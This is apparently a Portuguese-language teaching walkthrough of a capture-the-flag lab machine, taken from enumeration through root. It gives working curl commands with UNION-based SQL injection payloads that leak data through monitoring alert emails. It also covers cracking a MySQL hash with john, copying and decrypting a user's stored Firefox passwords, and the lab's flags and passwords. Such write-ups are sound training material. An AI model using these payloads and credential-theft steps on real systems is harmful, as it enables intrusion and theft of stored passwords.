---
tags: [ctf, walkthrough, didatico, offsec, web, sqli, mysql, ssh, firefox, privesc]
alvo: 192.168.139.124
servico: FTP, SSH, HTTP
vulnerabilidades: enumeração web, credencial reaproveitada, SQL Injection, vazamento via e-mail, crack de hash, Firefox local password storage
nivel: iniciante
status: comprometido (root)
data: 2026-07-11
---

# Walkthrough Didático - Insanity Hosting Monitoring (192.168.139.124)

> Objetivo deste documento: conduzir um pentester iniciante, de ponta a ponta, desde a enumeração inicial ate a flag de root. O foco aqui nao e "decorar payload", e sim entender a sequencia mental: observar, levantar hipoteses, testar, interpretar e decidir o proximo passo.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`elliot.hash`).

## Cadeia da maquina

```text
nmap
-> feroxbuster / enumeração de diretorios
-> abrir os caminhos encontrados
-> identificar usuario no /news
-> credencial reaproveitada no monitoring/webmail
-> descobrir SQLi no parametro name do monitoring
-> forcar alerta por e-mail quando o host muda para DOWN
-> extrair bancos e users do MySQL
-> crack do hash com john
-> SSH como elliot
-> copiar logins.json + key4.db
-> decrypt da senha salva do root no Firefox
-> su para root
```

## Flags

```text
user/local.txt: 2f1fb356817bf7a5b1193b2563e2107e
root/proof.txt: 824e3845d2f264fa07979db574894c26
```

## Como usar este documento

Para cada fase voce vai ver:

- O que fazer
- Como o comando foi montado
- O que observar
- Por que essa decisao faz sentido

Se algo nao bater com a sua saida, nao pule para o proximo passo. Volte uma fase e valide a hipotese.

## Fase 0 - Preparacao

### O que fazer

```bash
export TARGET=192.168.139.124
export BASE="http://$TARGET"
mkdir -p /tmp/lab-192.168.139.124
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `TARGET` | Guarda o IP do alvo e evita erro de digitação em varios comandos |
| `BASE` | Facilita o uso com `curl` |
| `mkdir -p` | Cria um workspace local para salvar saidas e provas |

### O que observar

Ter um diretorio de trabalho separado ajuda a nao misturar saida de diferentes alvos/labs.

### Por que

Em maquinas com muitos passos, o erro mais comum e perder o contexto. Organizar a saida desde o inicio economiza muito tempo.

## Fase 1 - Reconhecimento inicial com Nmap

### O que fazer

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n -oN /tmp/lab-192.168.139.124/nmap_all.txt "$TARGET"
```

Depois, fazer o scan detalhado nas portas encontradas:

```bash
nmap -sC -sV -p21,22,80 -oN /tmp/lab-192.168.139.124/nmap_detail.txt "$TARGET"
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as portas TCP | Nao assume que o alvo usa portas padrao |
| `--open` | Mostra apenas portas abertas | Reduz ruido |
| `-T5 --min-rate=5000` | Scaneamento agressivo | Em lab controlado, velocidade ajuda |
| `-Pn` | Nao faz ping de descoberta | Alguns labs bloqueiam ICMP |
| `-n` | Nao resolve DNS | Economiza tempo |
| `-sC -sV` | Scripts padrao + versao | Aprofunda o que ja foi achado |
| `-oN` | Salva a saida | Facilita reuso e revisao |

### O que foi encontrado

```text
21/tcp open ftp     vsftpd 3.0.2
22/tcp open ssh     OpenSSH 7.4
80/tcp open http    Apache httpd 2.4.6 (CentOS) PHP/7.2.33
```

### O que observar

- FTP anonimo habilitado
- SSH disponivel para acesso pos-exploracao
- HTTP em PHP 7.2, o que costuma indicar app legada e potencialmente vulneravel

### Por que

O nmap nao entrega o exploit, mas entrega o mapa. Ele diz onde vale gastar energia.

## Fase 2 - Descobrir diretórios com feroxbuster

### O que fazer

Rode primeiro um brute force de diretorios na raiz:

```bash
feroxbuster -u "$BASE/" \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x php,txt,bak,old,zip,tar,gz,sql,inc,conf \
  -t 30 --depth 2 --no-state -k \
  -o /tmp/lab-192.168.139.124/ferox_root.txt
```

Se quiser uma passada mais leve antes, use uma wordlist menor:

```bash
feroxbuster -u "$BASE/" \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,txt,bak \
  -t 20 --depth 1 --no-state -k
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `feroxbuster` | Faz brute force de caminhos HTTP |
| `-u "$BASE/"` | Define a base do alvo |
| `-w ...raft-medium-directories.txt` | Wordlist maior para achar rotas que nao aparecem em listas pequenas |
| `-x php,txt,bak,old,zip,tar,gz,sql,inc,conf` | Tenta extensoes comuns de arquivos de configuracao e backup |
| `-t 30` | Mais threads para acelerar em lab |
| `--depth 2` | Segue links e faz recursion curta |
| `--no-state` | Evita salvar estado de execucoes anteriores |
| `-k` | Aceita TLS sem validar certificado, se houver |
| `-o ...` | Guarda a saida para revisao |

### O que foi encontrado

- `/news`
- `/monitoring`
- `/webmail`
- `/phpmyadmin`
- `/data`
- `/phpinfo.php`

### O que observar

O feroxbuster nao entrega o valor sozinho. Ele te diz **quais portas lógicas a aplicação abriu**. Depois disso, você entra manualmente em cada uma.

### Por que

Em web enum, o caminho didático correto é:

```text
nmap -> feroxbuster -> abrir rotas achadas -> procurar pistas humanas
```

Isso evita o salto mental de sair clicando em `/news` sem explicar de onde aquilo veio.

## Fase 3 - Abrir os caminhos encontrados e achar o usuário

### O que fazer

Agora sim, entre manualmente nas rotas achadas pelo `feroxbuster`:

```bash
curl -i "$BASE/news/"
curl -i "$BASE/monitoring/"
curl -i "$BASE/webmail/"
curl -i "$BASE/phpmyadmin/"
curl -i "$BASE/data/"
```

Confira o conteúdo de `/news` com mais calma:

```bash
curl -s "$BASE/news/" | grep -niE 'Otis|monitor|news|team'
```

### O que observar

- `/news` exibe um texto com o nome `Otis`
- `/monitoring` redireciona para login
- `/webmail` redireciona para SquirrelMail
- `/phpmyadmin` esta exposto
- `/data` tem autoindex e arquivos `EMPTY` e `VERSION`

### Por que

O nome `Otis` e a primeira pista humana forte. A partir daqui a hipotese passa a ser credencial reaproveitada.

## Fase 4 - Encontrar credencial reaproveitada

### O que fazer

Validar login no monitoring:

```bash
curl -i -c /tmp/lab-192.168.139.124/mon.cookies -b /tmp/lab-192.168.139.124/mon.cookies -X POST \
  -d 'username=otis&password=123456' \
  "$BASE/monitoring/index.php"
```

Validar acesso autenticado:

```bash
curl -i -b /tmp/lab-192.168.139.124/mon.cookies "$BASE/monitoring/index.php"
```

Validar login no webmail:

```bash
curl -i -c /tmp/lab-192.168.139.124/web.cookies -b /tmp/lab-192.168.139.124/web.cookies -X POST \
  -d 'login_username=otis&secretkey=123456&js_autodetect_results=1&just_logged_in=1' \
  "$BASE/webmail/src/redirect.php"
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `-c` / `-b` | Guarda e reutiliza cookies de sessao |
| `username=otis&password=123456` | Credencial encontrada pela enumeracao |
| `login_username` / `secretkey` | Campos do SquirrelMail |

### O que observar

- `otis:123456` entra no monitoring
- `otis:123456` entra no webmail
- O dashboard mostra um host inicial `Localhost`

### Por que

Antes de tentar SQLi, vale confirmar se o painel autentica com uma credencial simples. Muitas maquinas reaproveitam senha fraca para reduzir a complexidade inicial.

## Fase 5 - Entender o painel e o fluxo do monitoring

### O que fazer

Abrir a pagina principal autenticada:

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies "$BASE/monitoring/index.php" | sed -n '1,220p'
```

Abrir a pagina de edicao de host:

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies "$BASE/monitoring/index.php?page=modify&name=Localhost" | sed -n '1,220p'
```

### O que observar

O formulario usa estes campos:

- `name`
- `ipAddress`
- `originalName`

### Conceito

O parametro mais importante aqui nao e necessariamente o que parece "bonito". Em CTF, o campo que volta para o banco costuma ser o que importa. Aqui o `name` virou o melhor candidato para SQLi.

### Por que

Voce precisa entender o fluxo da aplicacao antes de atacar. A maquina nao expõe a falha no login; expõe na edicao do host.

## Fase 6 - Confirmar a SQLi

### O que fazer

Testar uma aspas simples no parametro `name`:

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies --get \
  --data-urlencode 'page=modify' \
  --data-urlencode "name=Localhost'" \
  "$BASE/monitoring/index.php" | xxd -g1
```

### O que observar

O retorno vira apenas:

```text
Error
```

Esse erro curto confirma comportamento anormal de SQL.

### Conceito

Uma SQLi normalmente se denuncia por:

- diferenca de tamanho
- mensagem de erro
- diferenca de tempo
- diferenca de conteudo

Aqui, a melhor evidencia veio de erro curto ao inserir aspas.

### Por que

O objetivo desta fase e confirmar a superficie exata antes de partir para UNION.

### Testes uteis de validacao

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies --get \
  --data-urlencode 'page=modify' \
  --data-urlencode "name=Localhost' AND '1'='1" \
  "$BASE/monitoring/index.php"

curl -s -b /tmp/lab-192.168.139.124/mon.cookies --get \
  --data-urlencode 'page=modify' \
  --data-urlencode "name=Localhost' AND '1'='2" \
  "$BASE/monitoring/index.php"
```

Se ambos retornam `Error`, a aplicacao pode estar escapando alguns testes simples, mas a diferenca de resposta continua mostrando que o parametro e especial.

## Fase 7 - Explorar o sistema de alertas por e-mail

### O que fazer

Primeiro criar um host que fique `UP`:

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies -X POST \
  --data-urlencode 'name=notify-test' \
  --data-urlencode 'ipAddress=127.0.0.1' \
  "$BASE/monitoring/index.php"
```

Esperar o ciclo do monitor:

```bash
sleep 70
```

Depois alterar o host para um IP invalido para forcar `DOWN`:

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies -X POST \
  --data-urlencode 'name=notify-test' \
  --data-urlencode 'ipAddress=192.168.150.154' \
  --data-urlencode 'originalName=notify-test' \
  "$BASE/monitoring/index.php"
```

Abrir a caixa de entrada:

```bash
curl -s -b /tmp/lab-192.168.139.124/web.cookies \
  "$BASE/webmail/src/right_main.php?mailbox=INBOX&startMessage=1" | grep -Eo 'read_body\.php[^"]+|monitor@localhost.localdomain|WARNING|DOWN|Subject'
```

### O que observar

Chegam e-mails do monitor com algo como:

```text
notify-test is down. Please check the report below for more information.
```

### Conceito

Aqui a aplicacao nao devolve a SQLi diretamente na resposta web. Ela deixa o resultado aparecer no relatorio por e-mail. Isso e importante: o canal de exfiltracao nao e o mesmo canal da entrada.

### Por que

Em muitos labs, o payload certo nao produz saida visivel na pagina. O humano precisa entender o fluxo assíncrono: cadastrar -> aguardar job -> ler e-mail.

## Fase 8 - Dump da base via SQLi

### O que fazer

Usar a SQLi no `name` para listar bancos:

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies --get \
  --data-urlencode 'page=modify' \
  --data-urlencode 'name=sqli" UNION SELECT NULL,NULL,NULL,SCHEMA_NAME FROM information_schema.SCHEMATA; #' \
  "$BASE/monitoring/index.php"
```

### O que foi obtido

Nos e-mails do webmail apareceram:

```text
information_schema
monitoring
mysql
performance_schema
```

### O que observar

Esse passo confirma duas coisas:

1. a SQLi funciona de verdade;
2. o banco que importa para privesc esta no MySQL interno.

### Proximo teste

Agora dumpar a tabela `mysql.user` para obter usuario e hash:

```bash
curl -s -b /tmp/lab-192.168.139.124/mon.cookies --get \
  --data-urlencode 'page=modify' \
  --data-urlencode 'name=dump-users" UNION SELECT 1,user,password,authentication_string FROM mysql.user; #' \
  "$BASE/monitoring/index.php"
```

### O que observar

O e-mail passou a mostrar:

```text
root,*CDA244FF510B063DA17DFF84FF39BA0849F7920F,
elliot,,*5A5749F309CAC33B27BA94EE02168FA3C3E7A3E9
```

### Conceito

`authentication_string` em MySQL 5.5 pode guardar hash no formato `*SHA1(SHA1(password))`. Esse hash e crackavel offline.

### Por que

O objetivo nao e "ver o banco". O objetivo e extrair uma credencial reutilizavel no sistema.

## Fase 9 - Cracking do hash com John

### O que fazer

Salvar o hash em arquivo:

```bash
printf 'elliot:*5A5749F309CAC33B27BA94EE02168FA3C3E7A3E9\n' > /tmp/lab-192.168.139.124/elliot.hash
```

Crackar:

```bash
john --format=mysql-sha1 --wordlist=/usr/share/wordlists/rockyou.txt /tmp/lab-192.168.139.124/elliot.hash
john --format=mysql-sha1 --show /tmp/lab-192.168.139.124/elliot.hash
```

### O que observar

Senha recuperada:

```text
elliot:elliot123
```

### Conceito

Cracking offline e melhor que tentar adivinhar no login porque:

- nao bloqueia conta
- nao gera alerta de brute force
- pode usar wordlists grandes

### Por que

Uma vez que o hash saiu do banco, o problema deixa de ser web e vira quebra de senha.

## Fase 10 - SSH como elliot

### O que fazer

```bash
sshpass -p 'elliot123' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null elliot@192.168.139.124
```

Dentro da sessao:

```bash
id
hostname
find /home/elliot -maxdepth 2 -type f \( -name local.txt -o -name user.txt \) -exec cat {} \;
```

### O que foi obtido

```text
local.txt: 2f1fb356817bf7a5b1193b2563e2107e
```

### O que observar

O home do `elliot` mostrou a pasta `.mozilla/firefox`, que e o caminho para a privesc.

### Conceito

Quando a credencial vaza do banco, o acesso por SSH costuma ser o proximo degrau logico. Depois disso, passa a valer a enumeracao local.

## Fase 11 - Firefox local storage

### O que fazer

Copiar apenas os arquivos necessarios para o host local:

```bash
mkdir -p /tmp/lab-192.168.139.124/firefox-profile
for f in logins.json key4.db cert9.db cookies.sqlite; do
  sshpass -p 'elliot123' scp -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    "elliot@192.168.139.124:/home/elliot/.mozilla/firefox/esmhp32w.default-default/$f" \
    /tmp/lab-192.168.139.124/firefox-profile/
done
```

Rodar o decryptor:

```bash
git clone --depth 1 https://github.com/unode/firefox_decrypt.git /tmp/lab-192.168.139.124/firefox_decrypt
python3 /tmp/lab-192.168.139.124/firefox_decrypt/firefox_decrypt.py /tmp/lab-192.168.139.124/firefox-profile
```

### O que foi recuperado

```text
Website:   https://localhost:10000
Username: 'root'
Password: 'S8Y389KJqWpJuSwFqFZHwfZ3GnegUa'
```

### Conceito

Firefox guarda senhas em `logins.json`, mas a chave de decrypt fica em `key4.db` e `cert9.db`. Sem esses arquivos juntos, o segredo nao sai.

### Por que

Essa maquina ensina uma lição de privesc muito comum: a credencial do root nao vem de `sudo`; vem de um artefato local esquecido.

## Fase 12 - Root

### O que fazer

Como o SSH direto como root nao aceitou a senha, usar `su` a partir da sessao do `elliot`:

```bash
sshpass -p 'elliot123' ssh -tt -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null elliot@192.168.139.124 \
  "su - root -c 'id; find /root -maxdepth 2 -type f \\( -name proof.txt -o -name root.txt \\) -exec cat {} \\;'"
```

### O que foi obtido

```text
/root/proof.txt: 824e3845d2f264fa07979db574894c26
```

### O que observar

O acesso root foi validado via `su`, nao via SSH direto. Isso e normal em varios labs: a senha salva e valida para escalada local, nao necessariamente para login remoto.

## Resumo da tomada de decisao

```text
nmap mostrou 21/22/80
-> /news entregou o nome Otis
-> otis:123456 funcionou no monitoring e webmail
-> monitoring mostrou `name` como melhor superficie
-> aspas em `name` deram `Error`
-> host em `UP` e depois `DOWN` gerou e-mail
-> e-mail revelou `information_schema`, depois `mysql.user`
-> hash de elliot foi crackado
-> SSH como elliot
-> Firefox local files revelaram senha do root
-> su para root
```

## Conceitos que o iniciante precisa guardar

- `autoindex` nao e enfeite: e vazamento de superficie
- login nao e sempre o ponto vulneravel
- SQLi pode aparecer em pagina autenticada
- nem toda exfiltracao volta na resposta HTTP; as vezes vai para e-mail
- hash roubado nao e senha pronta; precisa de cracking
- privesc nem sempre e kernel ou sudo; pode ser artefato de navegador

## Troubleshooting

### O `monitoring` nao loga com `otis:123456`

Confirme que voce esta usando o formulario certo e os cookies corretos. Em labs assim, errar nome de campo e suficiente para parecer que a credencial nao funciona.

### O e-mail nao chega

Espere pelo ciclo do monitor. Depois de criar ou alterar o host, aguarde perto de 60 segundos e confira novamente a caixa de entrada.

### A SQLi nao mostra nada

Teste primeiro com uma aspas simples no `name`. Se a pagina responder `Error`, volte para o payload e ajuste a sintaxe. Nem sempre o primeiro `UNION` entra de primeira.

### O `scp` falha com wildcard

Copie arquivos individualmente, sem `*` no lado remoto. No `zsh`, glob remoto pode quebrar se nao estiver entre aspas.

### O `ssh` como root falha

Use a senha do root via `su` a partir da sessao do `elliot`. A senha recuperada do Firefox pode nao servir para SSH direto.

## Boas praticas para um humano

1. Nao pule a enumeracao.
2. Valide uma hipoteses por vez.
3. Use a resposta do alvo como guia.
4. Prefira payload minimo antes de payload grande.
5. Se um canal nao mostra dado, procure outro canal do sistema.

## Checklist final

- [x] Nmap completo
- [x] Enumeracao web
- [x] Credencial reaproveitada
- [x] Login no monitoring
- [x] Login no webmail
- [x] SQLi confirmada
- [x] Alertas por e-mail validados
- [x] Dump de `mysql.user`
- [x] Cracking de hash
- [x] SSH como `elliot`
- [x] Firefox decrypt
- [x] Root via `su`
